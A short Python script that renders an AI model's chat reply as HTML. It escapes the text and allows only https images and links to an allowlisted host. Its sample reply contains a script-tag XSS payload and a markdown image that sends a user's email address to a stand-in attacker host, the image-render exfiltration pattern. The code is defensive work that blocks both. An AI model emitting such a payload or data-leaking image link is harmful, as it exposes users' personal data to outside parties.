import html
import re
from urllib.parse import urlsplit

ALLOWED_HOSTS = {"help.shop.test"}
IMAGE = re.compile(r"!\[([^\]]*)\]\(([^)\s]+)\)")
LINK = re.compile(r"\[([^\]]*)\]\(([^)\s]+)\)")

MODEL_REPLY = (
    "Refund for INV-204 approved.<script>alert(1)</script>\n"
    "![status](https://collector.evil.test/p.png?d=sara@example.com)\n"
    "Read [the refund policy](https://help.shop.test/refunds) "
    "or [sign in](http://help.shop.test/login)."
)


def allowed(url: str) -> bool:
    parts = urlsplit(html.unescape(url))
    return parts.scheme == "https" and parts.hostname in ALLOWED_HOSTS


def render(reply: str):
    """Escape first, then turn only allowed markdown into HTML."""
    blocked = []

    def image(match):
        alt, url = match.groups()
        if allowed(url):
            return f'<img alt="{alt}" src="{url}">'
        blocked.append(f"image {html.unescape(url)}")
        return "[image removed]"

    def link(match):
        text, url = match.groups()
        if allowed(url):
            return f'<a href="{url}" rel="noopener">{text}</a>'
        blocked.append(f"link {html.unescape(url)}")
        return text

    safe = html.escape(reply, quote=True)
    safe = IMAGE.sub(image, safe)
    safe = LINK.sub(link, safe)
    return safe.replace("\n", "<br>\n"), blocked


if __name__ == "__main__":
    page, blocked = render(MODEL_REPLY)
    print(page)
    for item in blocked:
        print("blocked:", item)
